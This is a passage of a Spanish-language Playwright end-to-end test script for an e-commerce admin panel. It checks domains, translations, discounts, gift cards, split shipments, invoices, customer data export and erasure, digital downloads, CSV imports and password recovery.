    await pag.fill("#hostname", "sin-punto"); await pag.click(".hoja button[type=submit]"); await pag.wait_for_selector(".hoja .campo .err")
    comprobar(await sale_en_hoja("Escribe un dominio válido"), "Lo que no es un dominio se señala en su campo", ancho)
    await pag.fill("#hostname", f"https://WWW.BiciSur{ancho}.es/"); await pag.click(".hoja button[type=submit]"); await aviso("Dominio añadido")
    await pag.wait_for_selector(".dominio")
    comprobar(await sale(f"www.bicisur{ancho}.es", "Falta comprobarlo", f"_zoco.www.bicisur{ancho}.es", "TXT"), "Añadido, enseña el dominio limpio y el registro TXT que hay que poner", ancho)
    await medir(pag, ancho, "tienda-dominios")
    await pag.click("button:has-text('Comprobar')"); await pag.wait_for_selector(".dominio .alerta")
    comprobar(await sale("Falta configurar adónde apuntan los dominios"), "Sin configurar el servidor, comprobar dice qué falta junto al dominio", ancho)
    await pag.click("text=Quitar este dominio"); await pag.wait_for_selector(".hoja")
    await medir(pag, ancho, "hoja-quitar-dominio", completa=False)
    await pag.click(".hoja .btn.principal"); await aviso("Dominio quitado")
    await pag.wait_for_selector("text=Aún no hay dominios propios")
    # Traducciones: la tienda está en español y en inglés. Aquí la IA no está conectada: se dice, y se traduce a mano (escribir y quitar).
    await pag.goto(f"{BASE}/tiendas/{tienda}/traducciones", wait_until="networkidle")
    comprobar(await sale("La IA no está conectada", "Qué traducir", "Botones y avisos de la tienda", "Todo traducido"), "Traducciones: avisa de que la IA no está conectada y enseña los grupos, con los botones y avisos en inglés de serie", ancho)
    await medir(pag, ancho, "tienda-traducciones")
    await pag.locator("a.fila", has_text="Productos").click(); await pag.wait_for_selector(".traduccion")
    comprobar(await pag.locator("button", has_text="Traducir con IA").count() == 0 and await pag.locator(".traduccion .traducido.sin").count() >= 1, "Sin IA no se ofrece traducir con ella; lo que falta se ve como sin traducir", ancho)
    await medir(pag, ancho, "tienda-traducciones-productos")
    await pag.locator(".traduccion").first.locator("button", has_text="Escribir").click(); await pag.wait_for_selector(".hoja #traduccion")
    await pag.click(".hoja button[type=submit]"); await pag.wait_for_selector(".hoja .campo .err")
    comprobar(await sale_en_hoja("Escribe la traducción"), "Una traducción vacía no se guarda, y se dice junto al campo", ancho)
    await medir(pag, ancho, "hoja-traduccion", completa=False)
    await pag.fill("#traduccion", "Translated by hand"); await pag.click(".hoja button[type=submit]"); await aviso("Traducción guardada")
    await pag.wait_for_selector(".traduccion .traducido:has-text('Translated by hand')")
    comprobar(await pag.locator(".traduccion").first.locator(".pildora", has_text="Revisado").count() == 1, "Lo que se escribe a mano queda revisado", ancho)
    await medir(pag, ancho, "tienda-traducciones-escrita")
    await pag.locator(".traduccion").first.locator("button.discreto", has_text="Quitar").click(); await pag.wait_for_selector(".hoja .btn.principal")
    await medir(pag, ancho, "hoja-quitar-traduccion", completa=False)
    await pag.click(".hoja .btn.principal"); await aviso("Traducción quitada")
    await pag.wait_for_function("() => !document.body.innerText.includes('Translated by hand')")
    comprobar(await pag.locator(".traduccion").first.locator(".traducido.sin").count() == 1, "Al quitarla vuelve a estar sin traducir", ancho)
    # Descuentos: crear un cupón (lo que falta se señala), pausarlo, verlo en la lista y borrarlo.
    await pag.goto(f"{BASE}/productos/descuentos?tienda={tienda}", wait_until="networkidle")
    comprobar(await sale("Aún no hay descuentos", "Descuentos y cupones"), "Sin descuentos, la lista explica qué se puede hacer", ancho)
    await medir(pag, ancho, "descuentos-vacio")
    await pag.click("text=Crear descuento"); await pag.wait_for_selector("#name")
    await pag.click("text=Crear el descuento"); await pag.wait_for_selector(".campo .err")
    comprobar(await pag.locator(".campo .err").count() >= 2, "Sin nombre ni porcentaje ni código, se señala cada campo", ancho)
    await medir(pag, ancho, "descuento-errores")
    await pag.fill("#name", "Bienvenida"); await pag.fill("#percent", "10"); await pag.fill("#code", "bienvenida10")
    await pag.click("text=Crear el descuento"); await aviso("Descuento creado")
    await pag.wait_for_url(re.compile(r"/productos/descuentos/[0-9a-f-]{36}\?tienda="))
    await pag.wait_for_function("[...document.querySelectorAll('.pildora')].some((x) => x.textContent === 'Activo')", timeout=10000)
    comprobar(await sale("Aún no se ha usado") and await pag.input_value("#code") == "BIENVENIDA10", "Creado, el descuento queda activo con su código en mayúsculas", ancho)
    await medir(pag, ancho, "descuento")
    await pag.click("button:has-text('Pausar')"); await aviso("Descuento pausado")
    await pag.wait_for_function("[...document.querySelectorAll('.pildora')].some((x) => x.textContent === 'Pausado')", timeout=10000)
    comprobar(await pag.locator("button:has-text('Activar')").count() == 1, "Pausado, ofrece activarlo otra vez", ancho)
    await pag.goto(f"{BASE}/productos/descuentos?tienda={tienda}", wait_until="networkidle")
    comprobar(await sale("Bienvenida", "10 % en todo el pedido · Cupón BIENVENIDA10 · sin usar", "Pausado"), "La lista dice qué rebaja, cómo se aplica, cuánto se ha usado y en qué está", ancho)
    await medir(pag, ancho, "descuentos")
    await pag.click("a:has-text('Editar')"); await pag.wait_for_selector("#name")
    await pag.click("text=Borrar este descuento"); await pag.wait_for_selector(".hoja")
    await medir(pag, ancho, "hoja-borrar-descuento", completa=False)
    await pag.click(".hoja .btn.principal"); await aviso("Descuento borrado")
    await pag.wait_for_url(re.compile(r"/productos/descuentos\?tienda="))
    comprobar(await sale("Aún no hay descuentos"), "Borrado, desaparece de la lista", ancho)
    # Un «lleva 3 y paga 2» que se aplica solo.
    await pag.click("text=Crear descuento"); await pag.wait_for_selector("#name")
    await pag.fill("#name", "Tres por dos"); await pag.select_option("#kind", "buy_x_get_y"); await pag.select_option("#como", "solo")
    await pag.fill("#lleva", "2"); await pag.fill("#paga", "2"); await pag.click("text=Crear el descuento"); await pag.wait_for_selector(".campo .err")
    comprobar(await sale("Tienen que ser más de las que se pagan"), "En «lleva y paga», llevar las mismas que se pagan se señala", ancho)
    await pag.fill("#lleva", "3"); await pag.click("text=Crear el descuento"); await aviso("Descuento creado")
    await pag.goto(f"{BASE}/productos/descuentos?tienda={tienda}", wait_until="networkidle")
    comprobar(await sale("Tres por dos", "Lleva 3 y paga 2 en todo el pedido · Se aplica solo"), "El «lleva 3 y paga 2» sale en la lista como se aplica", ancho)
    # Tarjetas regalo: dar una (su código se ve una sola vez), verla en la lista y en su ficha, y anularla. Y el formulario para venderlas.
    await pag.goto(f"{BASE}/productos/tarjetas?tienda={tienda}", wait_until="networkidle")
    comprobar(await sale("Aún no hay tarjetas regalo", "Venderlas en la tienda"), "Sin tarjetas regalo, la pantalla cuenta las dos maneras de darlas", ancho)
    await medir(pag, ancho, "tarjetas-vacio")
    await pag.click("button:has-text('Dar una tarjeta')"); await pag.wait_for_selector(".hoja #amount")
    await pag.click(".hoja button[type=submit]"); await pag.wait_for_selector(".hoja .campo .err")
    comprobar("saldo" in (await pag.inner_text(".hoja .campo:has(#amount)")).lower(), "Dar una tarjeta sin importe lo señala en su campo", ancho)
    await medir(pag, ancho, "hoja-tarjeta-errores", completa=False)
    await pag.fill("#amount", "50"); await pag.fill("#note", "Para Lucía, por su cumpleaños"); await pag.click(".hoja button[type=submit]")
    await pag.wait_for_selector("#codigo-nuevo"); codigo_regalo = await pag.input_value("#codigo-nuevo")
    comprobar(bool(re.fullmatch(r"[A-HJKMNP-Z2-9]{4}(-[A-HJKMNP-Z2-9]{4}){3}", codigo_regalo)) and await sale_en_hoja("Copia el código ahora: no se vuelve a enseñar"), "Creada, enseña su código una sola vez y avisa de copiarlo", ancho)
    await medir(pag, ancho, "hoja-tarjeta-creada", completa=False)
    await pag.click(".hoja button:has-text('Cerrar')"); await pag.wait_for_selector(".hoja", state="detached")
    comprobar(await sale("····" + codigo_regalo[-4:], "Para Lucía, por su cumpleaños", "Con saldo") and codigo_regalo not in await pag.content(), "En la lista sale por sus cuatro últimos caracteres, con su nota y su saldo, sin el código", ancho)
    await medir(pag, ancho, "tarjetas")
    await pag.locator("a.btn.mini", has_text="Ver").first.click(); await pag.wait_for_selector("text=Movimientos")
    comprobar(await sale("Saldo inicial", "No caduca", "El código entero no se guarda"), "La ficha de la tarjeta enseña su saldo, sus movimientos y que el código no se guarda", ancho)
    await medir(pag, ancho, "tarjeta")
    await pag.click("button:has-text('Anular la tarjeta')"); await pag.wait_for_selector(".hoja")
    await medir(pag, ancho, "hoja-anular-tarjeta", completa=False)
    await pag.click(".hoja .btn.principal"); await aviso("Tarjeta anulada")
    await pag.wait_for_function("[...document.querySelectorAll('.pildora')].some((x) => x.textContent === 'Anulada')", timeout=10000)
    comprobar(await pag.locator("button:has-text('Anular la tarjeta')").count() == 0, "Anulada, ya no ofrece anularla", ancho)
    await pag.goto(f"{BASE}/productos/nuevo?tienda={tienda}&tarjeta=1", wait_until="networkidle")
    comprobar(await pag.input_value("#title") == "Tarjeta regalo" and await pag.locator("#taxClassId").count() == 0 and await sale("Se vende sin IVA", "Crear la tarjeta regalo"), "Crear la tarjeta regalo como producto no pregunta por impuestos ni por cómo se entrega", ancho)
    await medir(pag, ancho, "producto-tarjeta-nuevo")
    await pag.click(".pie-asis button[type=submit]"); await pag.wait_for_selector(".campo:has(#amount) .err")
    comprobar("importe de la tarjeta" in await pag.inner_text(".campo:has(#amount)") and await pag.locator("#vendor, #barcode").count() == 0, "Una tarjeta regalo sin importe se señala en su campo, y no pregunta por marca ni código de barras", ancho)
    await medir(pag, ancho, "producto-tarjeta-errores")
    await pag.goto(f"{BASE}/tiendas/{tienda}", wait_until="networkidle")
    await pag.click("text=Retirar de internet"); await pag.wait_for_selector(".hoja")
    await medir(pag, ancho, "hoja-retirar-tienda", completa=False)
    await pag.click(".hoja .btn.principal"); await aviso("Tienda retirada de internet")
    comprobar(await sale("Mientras está en borrador nadie de fuera la ve") and "Borrador" in await pag.inner_text(".cabecera"), "Retirada, vuelve a borrador", ancho)
    r = await fuera.request.get(f"{BASE}/api/v1/storefront/{tienda}")
    comprobar(r.status == 404, "Retirada, deja de verse al momento", ancho)
    await fuera.close()

    # ───── Envíos por partes: un pedido de dos unidades sale en dos paquetes ─────
    t_id, p_id = re.search(r"/pedidos/([0-9a-f-]{36})/([0-9a-f-]{36})$", ficha_pedido).groups()
    linea = (await api(pag, "GET", f"/stores/{t_id}/orders/{p_id}"))["datos"]["items"][0]
    forma = next(f for f in (await api(pag, "GET", f"/stores/{t_id}/payment-methods"))["datos"]["data"] if f["provider"] == "prueba")["id"]
    en_dos = (await api(pag, "POST", f"/stores/{t_id}/orders", {"email": f"paquetes.{ancho}@ejemplo.es", "items": [{"variantId": linea["variantId"], "quantity": 2}]}))["datos"]["id"]
    comprobar((await api(pag, "POST", f"/stores/{t_id}/orders/{en_dos}/payments", {"paymentMethodId": forma}))["status"] == 201, "El pedido de dos unidades se cobra", ancho)
    await pag.goto(f"{BASE}/pedidos/{t_id}/{en_dos}", wait_until="networkidle")
    await pag.click("text=Dar salida al pedido"); await pag.wait_for_selector(".hoja")
    comprobar(await pag.locator(".hoja .seg button[aria-pressed=true]", has_text="Todo el pedido").count() == 1 and "Salen 2 unidades en un solo paquete" in await pag.inner_text(".hoja") and await pag.locator(".hoja input[id^='sale-']").count() == 0,
              "Al dar salida a un pedido de varias unidades, viene elegido que sale todo junto", ancho)
    await pag.click(".hoja .seg >> text=Solo una parte")
    sale_l = ".hoja input[id^='sale-']"
    comprobar(await pag.input_value(sale_l) == "2" and "faltan 2" in await pag.inner_text(".hoja"), "Al elegir «Solo una parte» sale cada producto con las unidades que faltan", ancho)
    await pag.fill(sale_l, "3"); await pag.click(".hoja button[type=submit]"); await pag.wait_for_selector(".hoja .alerta")
    comprobar("solo faltan 2 por salir" in await pag.inner_text(".hoja"), "No puede salir más de lo que falta, y se dice", ancho)
    await pag.fill(sale_l, ""); await pag.click(sale_l); await pag.keyboard.type("1", delay=60)
    await pag.click(".hoja #carrier"); await pag.keyboard.type("Correos", delay=20); await pag.click(".hoja #trackingNumber"); await pag.keyboard.type("PK1", delay=20)
    comprobar(await pag.input_value(sale_l) == "1" and await pag.input_value(".hoja #carrier") == "Correos" and await pag.locator(".hoja .alerta").count() == 0, "Al corregir las unidades se va el aviso y cada cosa queda en su campo", ancho)
    await medir(pag, ancho, "hoja-salida-en-parte", completa=False)
    await pag.click(".hoja button[type=submit]"); await aviso("Ha salido una parte del pedido")
    comprobar(await sale("Salido en parte", "Han salido 1 de 2", "Falta por salir: 1 × ", "Correos · seguimiento PK1", "Ha salido", "Salida de una parte", "«1 unidad de 2 · Correos · seguimiento PK1»", "Dar salida a lo que falta", "Una parte de este pedido ya ha salido")
              and await pag.locator("main button:has-text('Actualizar')").count() == 1, "Tras la primera salida, el pedido dice qué ha salido, qué falta y ofrece dar salida al resto", ancho)
    await medir(pag, ancho, "pedido-salido-en-parte")
    await pag.click("main button:has-text('Actualizar')"); await pag.wait_for_selector(".hoja")
    comprobar(await pag.input_value(".hoja #carrier") == "Correos" and await pag.input_value(".hoja #trackingNumber") == "PK1", "Al actualizar un envío vienen puestos su transportista y su seguimiento", ancho)
    await pag.click(".hoja button[type=submit]"); await pag.wait_for_selector(".hoja .alerta")
    comprobar("No has cambiado nada" in await pag.inner_text(".hoja"), "Guardar sin cambiar nada lo dice en vez de apuntar un cambio vacío", ancho)
    await pag.select_option(".hoja #status", value="delivered")
    await medir(pag, ancho, "hoja-actualizar-envio", completa=False)
    await pag.click(".hoja button[type=submit]"); await aviso("Paquete entregado")
    comprobar(await sale("Entregado", "entregado el", "Paquete entregado") and await pag.locator("main button:has-text('Actualizar')").count() == 0, "Un paquete entregado lo dice con su fecha y ya no se actualiza", ancho)
    await pag.click("text=Dar salida a lo que falta"); await pag.wait_for_selector(".hoja")
    comprobar(await pag.locator(".hoja .seg").count() == 0, "Si solo falta una unidad, no se pregunta qué sale", ancho)
    await pag.click(".hoja #carrier"); await pag.keyboard.type("SEUR", delay=20)
    await pag.click(".hoja button[type=submit]"); await aviso("Ha salido lo que faltaba")
    comprobar(await sale("Completado", "Entrega (2 paquetes)", "Paquete 1: salió el", "Paquete 2: salió el", "1 × ", "SEUR", "Ha salido del almacén", "Pedido completado") and "Falta por salir" not in await pag.inner_text("main")
              and await pag.locator("main button:has-text('Dar salida')").count() == 0, "Con el segundo paquete, el pedido queda completado y enseña los dos, cada uno con lo suyo", ancho)
    await medir(pag, ancho, "pedido-en-dos-paquetes")

    await pag.goto(f"{BASE}/pedidos?tienda={tienda}", wait_until="networkidle")
    en_marcha = await pag.inner_text("main")
    comprobar("No hay pedidos en marcha" in en_marcha and "#1001" not in en_marcha and "#1002" not in en_marcha, "Completado uno y cancelado el otro, no queda ninguno en marcha", ancho)
    await pag.click(".pestanas >> text=Cancelados"); await pag.wait_for_url("**ver=cancelados**")
    comprobar(await sale(f"#1002 · mostrador.{ancho}@ejemplo.es", "Cancelado") and "#1001" not in await pag.inner_text("main"), "La pestaña de cancelados enseña solo el cancelado", ancho)
    await pag.click(".pestanas >> text=Todos"); await pag.wait_for_url("**ver=todos**")
    comprobar(await sale(f"#1001 · {cliente_largo}", "Devuelto", "#1002", "Cancelado"), "La pestaña «Todos» enseña los dos, cada uno con su estado", ancho)
    await medir(pag, ancho, "pedidos")
    # Las dos vistas de trabajo (lo que hay que preparar y lo que hay que cobrar) y el inicio, que ya cuenta con estos pedidos.
    await pag.click(".pestanas >> text=Por preparar"); await pag.wait_for_url("**ver=por-preparar**")
    comprobar(await sale("Nada por preparar"), "Sin nada cobrado y por salir, «Por preparar» lo dice", ancho)
    await medir(pag, ancho, "pedidos-por-preparar")
    await pag.click(".pestanas >> text=Por cobrar"); await pag.wait_for_url("**ver=por-cobrar**")
    comprobar(await sale("Nada por cobrar"), "Sin transferencias a la espera, «Por cobrar» lo dice", ancho)
    await pag.goto(BASE + "/", wait_until="networkidle")
    comprobar(await sale("Ventas de hoy", "Ventas del mes", "Pedidos del mes", "Compra media del mes", "Por hacer", "Últimos pedidos", "#1001", "Correo saliente") and "Llegará con la analítica" not in await pag.inner_text("main"),
              "El inicio enseña las ventas, lo que hay por hacer y los últimos pedidos, sin huecos de «próximamente»", ancho)
    await medir(pag, ancho, "inicio-con-pedidos")
    await pag.goto(f"{BASE}/pedidos?tienda={tienda}&ver=todos", wait_until="networkidle")
    await exportar(pag, ancho, "pedidos", "Número;Fecha;Estado", None)
    await pag.fill("#busca-pedidos", "1002"); await pag.click("form[role=search] button"); await pag.wait_for_url("**q=1002**")
    comprobar(await sale("#1002") and "#1001" not in await pag.inner_text("main"), "Buscar por número encuentra ese pedido aunque esté cancelado", ancho)
    await pag.fill("#busca-pedidos", "nadie con este correo"); await pag.click("form[role=search] button"); await pag.wait_for_selector("text=Ningún pedido coincide")
    await medir(pag, ancho, "pedidos-sin-coincidencias")
    await pag.goto(f"{BASE}/pedidos/facturas?tienda={tienda}", wait_until="networkidle")
    comprobar(await sale(numero_factura, "#1001", "#1002", "-129,00 €", "-50,00 €"), "La lista de facturas de la tienda trae las dos facturas y sus dos rectificativas", ancho)
    await medir(pag, ancho, "facturas")
    await pag.click(".pestanas >> text=Rectificativas"); await pag.wait_for_url("**ver=rectificativas**")
    comprobar(await sale("-129,00 €", "-50,00 €") and not any(t.strip().startswith(numero_factura) for t in await pag.locator("#lista-facturas b").all_inner_texts()), "La pestaña de rectificativas enseña solo las rectificativas", ancho)
    await medir(pag, ancho, "facturas-rectificativas")
    await pag.goto(f"{BASE}/tiendas/{tienda}", wait_until="networkidle")
    comprobar(await sale("Facturas de esta tienda", "Ya ha emitido 3 facturas: el prefijo ya no cambia", "La organización: Mis Tiendas Online, Sociedad Limitada"), "La tienda dice cuántas facturas lleva y con qué datos factura", ancho)
    await pag.goto(f"{BASE}/pedidos/{tienda}/00000000-0000-4000-8000-000000000000", wait_until="networkidle")
    comprobar("Página no encontrada" in await pag.inner_text("body"), "Un pedido que no existe da «no encontrado»", ancho)
    await pag.goto(ficha_cliente, wait_until="networkidle")
    comprobar(await sale("1 pedido", "Ver sus pedidos"), "La ficha del cliente cuenta su pedido y lleva a verlo", ancho)
    await pag.click("text=Ver sus pedidos"); await pag.wait_for_url("**/pedidos?**"); await pag.wait_for_load_state("networkidle")
    comprobar(await sale(f"#1001 · {cliente_largo}") and "#1002" not in await pag.inner_text("main"), "Desde la ficha del cliente se llega a sus pedidos, y solo a los suyos", ancho)

    await pag.goto(ficha_cliente, wait_until="networkidle")
    async with pag.expect_download() as bajada:
        await pag.click("text=Descargar todos sus datos")
    archivo = await (await bajada.value).path()
    datos_del_cliente = json.loads(pathlib.Path(archivo).read_text(encoding="utf-8"))
    comprobar(datos_del_cliente["customer"]["email"] == correo_cliente and len(datos_del_cliente["addresses"]) == 1 and datos_del_cliente["segments"] == ["Clientes del club"] and len(datos_del_cliente["consents"]) == 3 and [p["number"] for p in datos_del_cliente["orders"]] == [1001],
              "El archivo descargado trae sus datos, su dirección, su grupo, sus tres permisos y su pedido", ancho)
    await pag.click("text=Borrar sus datos personales"); await pag.wait_for_selector(".hoja")
    await medir(pag, ancho, "hoja-borrar-datos", completa=False)
    await pag.click(".hoja .btn.principal"); await aviso("Datos personales borrados")
    comprobar(await sale("Cliente sin datos", "Este cliente pidió que se borraran sus datos personales") and "Ortega" not in await pag.inner_text("main") and await pag.locator("main button").count() == 0,
              "Tras borrar sus datos no queda su nombre ni ningún botón para cambiarlo", ancho)
    await medir(pag, ancho, "cliente-borrado")
    await pag.goto(ficha_pedido, wait_until="networkidle")
    del_borrado = " ".join((await pag.inner_text("body")).split())
    comprobar("Cliente sin datos" in del_borrado and "Señas borradas a petición del cliente" in del_borrado and "13240 La Solana" in del_borrado and "Ortega" not in del_borrado and "cliente.invalid" not in del_borrado
              and correo_cliente not in del_borrado and "Calle Real" not in del_borrado and "Llamar antes" not in del_borrado and "54,95 €" in del_borrado, "El pedido de un cliente borrado conserva sus importes, sin su nombre, su correo, sus señas ni su nota", ancho)
    await medir(pag, ancho, "pedido-de-cliente-borrado")
    await pag.goto(f"{BASE}/clientes?tienda={tienda}", wait_until="networkidle")
    lista_clientes = await pag.inner_text("main")
    comprobar("Ortega" not in lista_clientes and "Marta Sánchez Prieto" in lista_clientes, "El cliente borrado ya no sale en la lista; la que compró en la tienda online, sí", ancho)
    await pag.goto(f"{BASE}/clientes/{tienda}/00000000-0000-4000-8000-000000000000", wait_until="networkidle")
    comprobar("Página no encontrada" in await pag.inner_text("body"), "Un cliente que no existe da «no encontrado»", ancho)

    # ───── Lo que se descarga: el pedido cobrado da su enlace, se descarga sin entrar y se pueden dar más descargas ─────
    variante = (await api(pag, "GET", f"/stores/{digital}/products/{producto_digital}"))["datos"]["variants"][0]["id"]
    forma = next(f for f in (await api(pag, "GET", f"/stores/{digital}/payment-methods"))["datos"]["data"] if f["provider"] == "prueba")["id"]
    venta = (await api(pag, "POST", f"/stores/{digital}/orders", {"email": f"compradora.{ancho}@ejemplo.es", "items": [{"variantId": variante, "quantity": 1}]}))["datos"]["id"]
    await pag.goto(f"{BASE}/pedidos/{digital}/{venta}", wait_until="networkidle")
    comprobar(await sale("Los enlaces de descarga salen solos en cuanto el pedido quede cobrado"), "Antes de cobrar, el pedido digital dice cuándo sale su enlace", ancho)
    comprobar((await api(pag, "POST", f"/stores/{digital}/orders/{venta}/payments", {"paymentMethodId": forma}))["status"] == 201, "El pedido digital se cobra", ancho)
    await pag.reload(wait_until="networkidle")
    comprobar(await sale("Control de gastos 2027.pdf", "Descargado 0 de 3 veces", "Vale hasta el", "Activo"), "Cobrado, el pedido enseña su descarga con sus límites", ancho)
    await medir(pag, ancho, "pedido-digital-cobrado")
    await pag.locator(".tarjeta", has_text="Descarga").locator("button", has_text="Enlace").click(); await pag.wait_for_selector(".hoja #enlace-descarga")
    enlace = await pag.input_value(".hoja #enlace-descarga")
    comprobar(f"/api/v1/storefront/{digital}/downloads/" in enlace, "Sale un enlace de descarga para mandárselo al cliente", ancho)
    await medir(pag, ancho, "hoja-enlace-descarga", completa=False)
    bajada = await pag.request.get(enlace.replace("http://localhost:3102", BASE))
    comprobar(bajada.status == 200 and bajada.headers.get("content-type") == "application/pdf" and (await bajada.body()).startswith(b"%PDF"), "Con el enlace se descarga el PDF, sin entrar en ningún sitio", ancho)
    await pag.click(".hoja >> text=Cerrar"); await pag.reload(wait_until="networkidle")
    comprobar(await sale("Descargado 1 de 3 veces"), "La descarga queda contada", ancho)
    await pag.locator(".tarjeta", has_text="Descarga").locator("button", has_text="Dar más").click(); await pag.wait_for_selector(".hoja #extraDownloads")
    await medir(pag, ancho, "hoja-dar-mas-descargas", completa=False)
    await pag.click(".hoja button[type=submit]"); await aviso("Enlace ampliado")
    comprobar(await sale("Descargado 1 de 6 veces"), "Se le pueden dar más descargas al cliente", ancho)

    # ───── Importar: productos desde un CSV de Shopify y clientes desde uno de Excel ─────
    await pag.goto(f"{BASE}/productos?tienda={tienda}", wait_until="networkidle")
    await pag.click("main >> button:has-text('Importar')"); await pag.wait_for_selector(".hoja")
    await medir(pag, ancho, "hoja-importar", completa=False)
    await pag.locator("input[aria-label='Elegir el archivo CSV']").set_input_files(str(ARCHIVOS / "productos-shopify.csv"))
    await pag.wait_for_selector(".hoja >> text=Se crearán")
    comprobar(await sale_en_hoja("de Shopify: 4 filas", "Se crearán 2 productos", "1 fila con errores: se saltarán", "Fila 5", "No se entiende el precio", "Traer también la foto", "Los productos que ya tengan fotos no se tocan")
              and await pag.locator(".hoja input[type=checkbox]").is_checked(),
              "Al comprobar un CSV de Shopify dice qué se creará, qué filas tienen errores y que puede traer sus fotos, sin guardar nada", ancho)
    await medir(pag, ancho, "hoja-importar-comprobado", completa=False)
    # Las fotos de este archivo de ejemplo están en una dirección que no existe: aquí se importa sin ellas (traerlas se prueba en las pruebas de la API).
    await pag.uncheck(".hoja input[type=checkbox]")
    await pag.click(".hoja button:has-text('Importar')"); await pag.wait_for_selector(".hoja >> text=Hecho:", timeout=60000)
    comprobar(await sale_en_hoja("Hecho: 2 productos creados. 1 fila no se ha podido traer"), "La importación termina y dice qué ha hecho", ancho)
    await medir(pag, ancho, "hoja-importar-hecho", completa=False)
    await pag.click(".hoja >> text=Cerrar"); await pag.wait_for_load_state("networkidle")
    comprobar(await sale("Culotte Pro con tirantes", "Bidón 750 ml"), "Los productos importados salen en la lista", ancho)
    await pag.goto(f"{BASE}/clientes?tienda={tienda}", wait_until="networkidle")
    await pag.click("main >> button:has-text('Importar')"); await pag.wait_for_selector(".hoja")
    await pag.locator("input[aria-label='Elegir el archivo CSV']").set_input_files(str(ARCHIVOS / "clientes.csv"))
    await pag.wait_for_selector(".hoja >> text=Se crearán")
    comprobar(await sale_en_hoja("Se crearán 2 clientes", "Fila 3", "La dirección está a medias"), "Al comprobar un CSV de clientes de Excel dice qué se creará y qué fila tiene la dirección a medias", ancho)
    await pag.click(".hoja button:has-text('Importar')"); await pag.wait_for_selector(".hoja >> text=Hecho:", timeout=60000)
    await pag.click(".hoja >> text=Cerrar"); await pag.wait_for_load_state("networkidle")
    comprobar(await sale("ana.garcia@ejemplo.es", "marta.ruiz@ejemplo.es"), "Los clientes importados salen en la lista", ancho)
    # La guía para traer una tienda entera: se elige de dónde viene y cada paso dice dónde sacar el archivo y tiene su botón.
    await pag.goto(f"{BASE}/tiendas/{tienda}/traer", wait_until="networkidle")
    comprobar(await sale("¿De dónde viene tu tienda?", "1. Los productos", "2. Los clientes", "3. El aspecto", "Lo que no se trae", "Ve a «Productos» y pulsa «Exportar»", "Los pedidos antiguos y sus facturas")
              and await pag.locator("main button:has-text('Importar productos')").count() == 1 and await pag.locator("main button:has-text('Importar clientes')").count() == 1,
              "Traer de otra tienda: los pasos de Shopify, con sus dos botones de importar y lo que no se trae", ancho)
    await medir(pag, ancho, "tienda-traer-shopify")
    await pag.click(".elige-uno button:has-text('WooCommerce')")
    comprobar(await sale("escritorio de WordPress", "Generar CSV", "Los productos agrupados no se traen") and await pag.get_attribute(".elige-uno button:has-text('WooCommerce')", "aria-checked") == "true", "Traer de otra tienda: al elegir WooCommerce cambian los pasos", ancho)
    await medir(pag, ancho, "tienda-traer-woocommerce")
    await pag.click(".elige-uno button:has-text('PrestaShop')")
    comprobar(await sale("Catálogo › Productos", "las combinaciones (tallas, colores) no vienen en él"), "Traer de otra tienda: al elegir PrestaShop cambian los pasos y se dicen sus límites", ancho)
    await medir(pag, ancho, "tienda-traer-prestashop")
    await pag.click("main button:has-text('Importar productos')"); await pag.wait_for_selector(".hoja")
    comprobar(await sale_en_hoja("Importar productos", "Shopify, WooCommerce o PrestaShop"), "Desde la guía se abre la misma hoja de importar", ancho)
    await pag.click(".hoja >> text=Cancelar")
    await medir(pag, ancho, "clientes-importados")

    # ───── Recuperar la contraseña por correo (solo en el primer ancho: cambia la contraseña de verdad) ─────
    anonimo = await nav.new_context(bypass_csp=True, viewport={"width": ancho, "height": alto}, locale="es-ES", timezone_id="Europe/Madrid")
    p3 = await anonimo.new_page()
    await p3.goto(BASE + "/recuperar", wait_until="networkidle")
    comprobar("no tiene el correo configurado" in await p3.inner_text("body"), "Debe avisar de que el correo no está configurado", ancho)
    await medir(p3, ancho, "recuperar")
    olvidar_topes()
    await p3.fill("#email", CORREO); await p3.click("button[type=submit]")
    await p3.wait_for_selector(".alerta.bien")
    await medir(p3, ancho, "recuperar-enviado")
    await p3.goto(BASE + "/restablecer", wait_until="networkidle")
    await medir(p3, ancho, "restablecer-sin-enlace")
    await p3.goto(BASE + "/restablecer?clave=un-enlace-inventado-que-no-vale-nada", wait_until="networkidle")
    await p3.fill("#password", "corta"); await p3.click("button[type=submit]")
    await p3.wait_for_selector("#password-error")
    await medir(p3, ancho, "restablecer-clave-corta")
    olvidar_topes()
    await p3.fill("#password", CLAVE_NUEVA); await p3.click("button[type=submit]")
    await p3.wait_for_selector(".alerta.error")
    await medir(p3, ancho, "restablecer-enlace-malo")
    if primera:
        await p3.wait_for_timeout(300)
        enlace = ultimo_enlace()
        comprobar(enlace is not None, "El correo de recuperación debe llevar el enlace", ancho)
        olvidar_topes()
        await p3.goto(BASE + enlace, wait_until="networkidle")
        await p3.fill("#password", CLAVE_NUEVA); await p3.click("button[type=submit]")
        await p3.wait_for_selector(".alerta.bien")
        await medir(p3, ancho, "restablecer-hecho")
        await pag.goto(BASE + "/", wait_until="networkidle")
        comprobar("/entrar" in pag.url, "Al restablecer la contraseña se cierran todas las sesiones", ancho)
        await entrar(pag, CLAVE)
        await pag.wait_for_selector(".alerta.error")
        comprobar(True, "La contraseña antigua deja de valer", ancho)
        await entrar(pag, CLAVE_NUEVA)
        await pag.wait_for_url(BASE + "/")
        # Se vuelve a la contraseña de siempre desde Configuración.
        await pag.goto(BASE + "/configuracion", wait_until="networkidle")
        olvidar_topes()
        await pag.fill("#currentPassword", CLAVE_NUEVA); await pag.fill("#newPassword", CLAVE)
        await pag.click("text=Cambiar la contraseña")
        await pag.wait_for_selector(".breve.ver")
        comprobar("Contraseña cambiada" in await pag.inner_text(".breve"), "Cambiar la contraseña debe confirmarlo", ancho)
    await anonimo.close()

    # ───── Salir ─────
    if movil:
        await pag.goto(BASE + "/", wait_until="networkidle")
        await pag.click(".inferior button"); await pag.click(".hoja >> text=Salir")
    else:
        await pag.click(".lateral .salir")
    await pag.wait_for_url(BASE + "/entrar")
    await pag.goto(BASE + "/configuracion", wait_until="networkidle")
    comprobar("/entrar" in pag.url, "Después de salir no se puede volver a entrar sin contraseña", ancho)
    if errores:
        fallos.append((ancho, "consola", sorted(set(errores))))
    await ctx.close()


async def main():
    async with async_playwright() as p:
        nav = await p.chromium.launch()
        for i, (ancho, alto) in enumerate(ANCHOS):
            try:
                await recorrido(nav, ancho, alto, primera=(i == 0))
            except Exception:
                # Si el recorrido se atasca, se guarda lo que había en pantalla para ver por qué.
                for n, contexto in enumerate(nav.contexts):
                    for pagina in contexto.pages:
